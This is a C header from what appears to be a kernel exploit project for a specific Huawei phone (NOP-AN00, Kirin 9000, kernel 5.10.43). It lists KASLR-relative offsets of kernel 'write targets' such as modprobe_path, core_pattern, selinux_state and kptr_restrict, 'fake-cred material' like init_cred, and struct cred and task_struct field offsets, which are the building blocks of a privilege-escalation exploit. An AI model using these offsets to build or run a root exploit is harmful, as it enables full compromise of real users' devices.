/* Static offsets for NOP-AN00 / Kirin 9000 / 5.10.43.
 *
 * All OFF_* values are (link-time address - 0xffffffc010000000); add the KASLR
 * slide measured for the current boot.  Sources: _work/out/kallsyms.json
 * (extracted from the vendor boot image) and the on-device disassembly checks
 * recorded in work/timer-98260/README.md.
 */
#ifndef T98260_TARGETS_H
#define T98260_TARGETS_H

/* --- write targets (zero-write goals) --- */
#define KERN_TEXT            0xffffffc010000000ULL  /* link-time _text */

#define OFF_SYSCTL_BOOTID    0x3eeac44ULL  /* u8 bootid[16]; 0444 readable oracle */
#define OFF_PANIC_ON_OOPS    0x36fd318ULL  /* int + int panic_timeout at +0x1c  */
#define OFF_KPTR_RESTRICT    0x36e3bc8ULL  /* int                                 */
#define OFF_DMESG_RESTRICT   0x3a901c0ULL  /* int (vendor no longer consults it)  */
#define OFF_SELINUX_STATE    0x3ebb068ULL  /* struct selinux_state (__randomize?) */
#define OFF_RANDOM_TABLE4    0x3b5e5e8ULL  /* struct ctl_table random_table[4]    */
#define OFF_MODPROBE_PATH    0x36d0388ULL  /* char[256] (UMH is compiled out)     */
#define OFF_CORE_PATTERN     0x3ac3108ULL  /* char[CORENAME_MAX_SIZE]             */

/* --- useful static kernel objects (fake-cred material) --- */
#define OFF_INIT_TASK        0x36f4980ULL
#define OFF_INIT_CRED        0x37048d0ULL
#define OFF_INIT_USER_NS     0x3703510ULL
#define OFF_INIT_GROUPS      0x3704978ULL
#define OFF_ROOT_USER        0x3703728ULL

/* --- struct cred (5.10, CONFIG_DEBUG_CREDENTIALS=n) --- */
#define CRED_USAGE           0x00
#define CRED_UID             0x04
#define CRED_GID             0x08
#define CRED_SUID            0x0c
#define CRED_SGID            0x10
#define CRED_EUID            0x14
#define CRED_EGID            0x18
#define CRED_FSUID           0x1c
#define CRED_FSGID           0x20
#define CRED_SECUREBITS      0x24
#define CRED_CAP_INH         0x28
#define CRED_CAP_PERM        0x30
#define CRED_CAP_EFF         0x38
#define CRED_CAP_BSET        0x40
#define CRED_CAP_AMB         0x48
#define CRED_SECURITY        0x78
#define CRED_USER            0x80
#define CRED_USER_NS         0x88
#define CRED_GROUP_INFO      0x90

/* --- struct task_struct (5.10.43, measured from disassembly) --- */
#define TASK_REAL_CRED       0x800
#define TASK_CRED            0x808
#define TASK_COMM            0x810
#define TASK_USAGE           0x28
#define TASK_POSIX_CPUTIMERS 0x7a8

#endif
